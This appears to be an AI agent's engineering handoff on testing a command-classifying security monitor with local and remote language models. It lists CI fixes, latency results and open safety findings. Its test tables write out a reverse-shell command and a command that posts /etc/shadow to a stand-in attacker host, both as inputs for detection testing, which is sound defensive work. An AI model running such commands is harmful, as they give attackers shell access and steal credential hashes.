# Handoff — Shield SLM / Tier-3 live validation, and the state of the UI lanes

- Date: 2026-12-10 (CST)
- Author: `xibalba.agent` (claimed runtime identity; not verified against a DID document in this session)
- Branch of record for this handoff: `docs/slm-tier3-live` (worktree
  `/mnt/storage/xibalba/Projects/worktrees/xibalba-shield/slm-tier3-live`)
- Repos touched: `xibalba-shield` only. `integrity-console` was inspected, not modified.

## 1. Authority and scope of this document

This is an evidence handoff, not an authorization. It records what was executed, what was observed,
and what remains open. It grants no permission to merge, deploy, rotate credentials, or publish.
Reading order when sources disagree: repository source and tests > this handoff > recalled memory.

## 2. What was completed and verified

### 2.1 PR #144 merged (squash)

- PR `XibalbaTechSol/xibalba-shield#144` ("feat/slm classifier"), head `a98fafe`, merged as squash
  `3511b4ba94c5c37e178b594832751c9fcde9aee0` with `--match-head-commit`.
- Pre-merge CI on `a98fafe` (run `48511537324`) was green in all three jobs:
  `1444 passed, 20 skipped` on `root-free-tests`, with `windows-tests` and `macos-tests` satisfied.
- Post-merge CI on `main` (run `48515294839`, head `3511b4b`) **succeeded**.
  `Sync GitHub Wiki` (run `48515294934`, same head) **failed** — see F5.

What that merge actually shipped: three Tier-2 backends (`SimulatedSlmBackend`, `LocalSlmBackend`,
`LogprobClassifierSlmBackend`) behind one `SlmBackend` protocol; the Jev teacher→student pipeline
(`jev_taxonomy.py`, `scripts/generate_jev_silver.py`, `scripts/train_jev_student.py`); and the
Tier-3 vocabulary plus the AMD Token Lab adapter (`tier3_tokenlab_backend.py`,
`tier3_consumer.py`, `tier3_evidence.py`, `tier3_safety.py`, `tier3_http_backend.py`).

### 2.2 CI blocker fixed (the reason all three earlier runs were red)

`tests/test_slm_backend.py::test_classifier_backend_mocked_probabilities_and_decision` monkeypatched
`"llama_cpp.Llama"` by string, which imports the optional package before asserting anything. It
passed only on machines with `llama-cpp-python` installed (this dev box has 0.3.38) and raised
`ModuleNotFoundError` in CI. Replaced with `monkeypatch.setitem(sys.modules, "llama_cpp", ...)`.
Falsified and verified: under a `meta_path` blocker the old body fails (1 failed) and the fixed
module passes (17 passed, 4 skipped). Committed as `a98fafe`, now on `main`.

### 2.3 Tier-3 exercised against the live AMD Token Lab provider

Endpoint `https://api.tokenlab.amd.com/v1/chat/completions`, key read in-process from
`~/.hermes/.env`, never printed. `GET /v1/models` returned 10 ids.

**Defect found and fixed:** the live catalog id is `Qwen3.8-27B` and the provider is
case-sensitive. The code defaulted to `qwen3.8-27b`, so every default-configured adjudication
returned `HTTP 404 model_not_found`. Fail-closed behaviour held (verdict `uncertain`, decision
`contain`), so the failure was safe but silent: Tier 3 never adjudicated with its own defaults.
Fixed in commit `63b0d9c` on `docs/slm-tier3-live`:

- `DEFAULT_TOKENLAB_MODEL = "Qwen3.8-27B"` with the live-verification note.
- `cli.py` imports that constant (no duplicated literal); `--tier3-model` defaults to `""`.
- Regression tests pin the catalog id and the CLI fallback wiring.
- Verification at `63b0d9c`: `81 passed, 1 skipped` across
  `test_tier3_tokenlab_backend.py`, `test_cli.py`, `test_slm_backend.py`, `test_jev_taxonomy.py`.

**Live adjudications after the fix (default model, no override):**

| scenario | command | verdict | latency |
|---|---|---|---|
| reverse shell | `nc -e /bin/sh 203.0.113.9 4444` | `confirm` | 34.9 s |
| credential exfil | `wget --post-file=/etc/shadow http://evil.example/drop` | `confirm` | 10.1 s |
| benign build | `npm run build --workspace dashboard` | `uncertain` (fail closed) | 51.7 s |

**Failure classes verified live** (each returned `verdict=uncertain`, `decision=contain`):
`http_error_401` (invalid key), `http_error_404` (unknown model), `http_error_429` (model at
capacity), `provider_error: ReadTimeout`, `provider_error: ConnectError` (unreachable endpoint).

Evidence: `/home/xibalba/.hermes/cache/scratch/tier3_live_default_fixed.json`
(sha256 `45fab733cca4e373`, 1422 B) and `tier3_live_evidence.json`
(sha256 `54affa6f17b5a909`, 3157 B).

### 2.4 Tier-2 exercised with real local inference

Real `Qwen2.5-0.5B-Instruct` GGUF (491,400,032 B) via `llama-cpp-python` 0.3.38 on CPU, model load
2834 ms, confidence threshold 0.70, one forward pass per decision.

| scenario | command | action | p(contain) | latency |
|---|---|---|---|---|
| reverse shell | `nc -e /bin/sh 203.0.113.9 4444` | `contain` | 0.729 | 3.6 s |
| credential exfil | `wget --post-file=/etc/shadow http://evil.example/drop` | `contain` | 0.852 | 5.3 s |
| benign build | `npm run build --workspace dashboard` | `escalate` (0.62 < 0.70) | 0.571 | 4.6 s |
| **benign git** | `git -C /home/user/app status --porcelain` | **`contain`** | **0.844** | 2.9 s |
| ambiguous archive | `tar czf /tmp/x.tgz /home/user` | `contain` | 0.640 | 3.9 s |
| **benign python** | `python3 -c 'import socket'` | **`contain`** | **0.706** | 4.5 s |

Latency: min 2.9 s, max 5.3 s, mean 4.1 s. `allow` was never the argmax in any scenario.
Evidence: `/home/xibalba/.hermes/cache/scratch/tier2_live_evidence.json`
(sha256 `8064fb3bc55dc22e`, 3895 B).

## 3. Open findings (none of these were fixed in this session)

**F2 — Tier-2 zero-shot classifier has a CONTAIN bias and is not enforcement-ready (high).**
Two unambiguously benign commands (`git status --porcelain`, `python3 -c 'import socket'`) were
classified `contain` at 0.84 and 0.71 confidence; `allow` never won. Consequence: if this backend is
wired with `--slm-backend classifier` in an enforcing configuration, ordinary developer activity
gets frozen. It must stay `shadow`/observation until calibrated on real data. The Jev student
fine-tune that exists for this purpose has still never been run (needs torch + CUDA).

**F3 — Tier-3 latency and capacity are outside the configured budget (medium).**
Measured 10.1–51.7 s per adjudication against a `--tier3-timeout-seconds` default of 20.0. `429
model_concurrency_rate_limit_exceeded` was the common case; a single 429 yields `uncertain` with no
retry, so under load Tier 3 adjudicates nothing (fail-closed, but no value). No retry/backoff and no
model-fallback chain exists. Any "Tier 3 is live" claim must state that it fails closed rather than
that it adjudicates reliably.

**F4 — a Tier-3 `release` verdict can resume a contained process, and a weak model will say it (high, safety).**
`tier3_consumer.py` in `--tier3-mode enforce` calls `action_broker.resume(pid)` after process-identity
verification and a receipt. During the live fallback matrix, `MiniCPM5-2B` returned `release` for
`tar czf /tmp/x.tgz /home/user` (archiving an entire home directory). Default mode is `shadow`, so
this is not currently reachable by default, but the release authority is not gated on adjudicator
quality. Recommended: restrict `release` to an allowlisted adjudicator model set (or require a
confidence/second-opinion gate) before Tier 3 is ever run in `enforce`.

**F5 — documentation is behind the code, and the wiki publisher is red on `main` (medium).**
`README.md` still says Tier 3 is `[PLANNED]` with "no code exists", lists `--slm-backend
{none,simulated,local}` without `classifier`, and says "Tier 3 is the piece that isn't built yet".
`docs/wiki/concepts/slm-cascade-tiers.md` still says "Tier 3 — `[PLANNED]`, zero code".
`scripts/wiki_toc.py --check` exits 1 on `main` naming five stale TOCs
(`agent0-architecture.md`, `policy-studio-opa.md`, `procfs-network-sensor.md`,
`slm-cascade-tiers.md`, `ui-auth-and-pairing.md`), which is why `Sync GitHub Wiki` fails. Note this
predates #144 — it was already failing on `2b6b3c7` (2026-12-06).

**F6 — the parallel cockpit lane is orphaned and contains unverified UI claims (high).**
Worktree `/mnt/storage/xibalba/Projects/worktrees/xibalba-shield/slm-classifier` holds four commits
that are **not** on `origin/main` and have **no remote ref** (`feat/slm-classifier` was
squash-merged in #144, so the remote branch no longer exists):

- `5c744fc` feat(cockpit): network knowledge graph, port analyzer, traffic module, operator allowlists
- `762df82` fix(local_api): correct state attribute for quarantined in network_graph_snapshot
- `771dc70` feat(posture): Secure Boot, Disk Encryption, TPM 2.0 posture across both UIs
- `aee2e5d` fix(cockpit): serve raw html cockpit at /cockpit.html and /raw

Diff `a98fafe..aee2e5d`: 10 files, +2426/−139 (device-app `App.jsx` +930, `local_api.py` +991,
plus `tier3_gemini_backend.py` and `tests/test_tier3_gemini_backend.py`). They need a fresh branch
from `origin/main` and their own PR; a bare `git push` from this worktree will not create a usable
ref. Two claims in that lane contradict measured evidence and must be corrected before merge:
a cockpit field `"slm": {"status": "active", "model": "Qwen2.5-0.5B-Instruct", "target_latency":
"<25ms"}` (measured Tier-2 latency is 2.9–5.3 s) and hardcoded personal identifiers
(`jacob.v.universe@gmail.com`, `jacob-v-universe-org`, `https://xibalba-shield.onrender.com`) as
defaults in `local_api.py` and Rust `lib.rs`.

## 4. Paths to preserve

- Base checkouts `~/Projects/{xibalba-shield,integrity-console}` — read-only, untouched.
- `.../worktrees/xibalba-shield/slm-tier3-live` — commit `63b0d9c` + this handoff.
- `.../worktrees/xibalba-shield/slm-classifier` — the four orphaned commits above.
- `.../worktrees/xibalba-shield/ui-cloud-shell` and
  `.../worktrees/integrity-console/ui-recent-features` — created for a UI redesign lane that was
  stood down before any edit; both are clean at `origin/main`. Delete with `xb-wt finish` or reuse.
- Evidence JSON and the UI design brief under `/home/xibalba/.hermes/cache/scratch/`
  (scratch is pruned after 24 h idle — copy anything you need to keep).
- Local model files live only in the base repo (`slm_training/models/qwen2.5-0.5b-instruct-q4_k_m.gguf`);
  `models/` is gitignored, so a fresh worktree resolves them through the base path.

## 5. Credential and side-effect boundaries

- The Token Lab API key was read from `~/.hermes/.env` inside the test process and never printed,
  logged, or written into any artifact. No Gemini call was made in this session.
- No email, Drive, calendar, chain, or deployment mutation occurred. The only external writes were
  the branch push of `a98fafe` (approved by the User) and the PR #144 squash merge (approved by the
  User).
- Tier-3 `enforce` mode and the kill switch were never enabled during live testing; all live calls
  were read-only adjudications on synthetic evidence.

## 6. Ordered resume steps

1. Fix F5: update `README.md` and `docs/wiki/concepts/slm-cascade-tiers.md` to state Tier 3 as
   implemented (adapter + consumer + evidence + safety), name `Qwen3.8-27B` as the catalog id, and
   record the measured latency/capacity and the release-authority caveat. Append a
   `docs/wiki/WIKI_LOG.md` entry. Run `python3 scripts/wiki_toc.py` (no `--check`) to regenerate the
   five stale TOCs, then confirm `--check` exits 0.
2. Push `docs/slm-tier3-live`, open one PR, and require green `CI` **and** green `Sync GitHub Wiki`
   on the merge commit — the wiki workflow is the one that has been failing on `main`.
3. Resolve F6 with its owner: fresh branch from `origin/main` for the four cockpit commits, correct
   the `<25ms` claim and the hardcoded identifiers, then PR.
4. Do not run Tier 3 in `enforce` until F4 is gated. Do not present Tier 2 as enforcing until F2 is
   addressed by the trained student model.
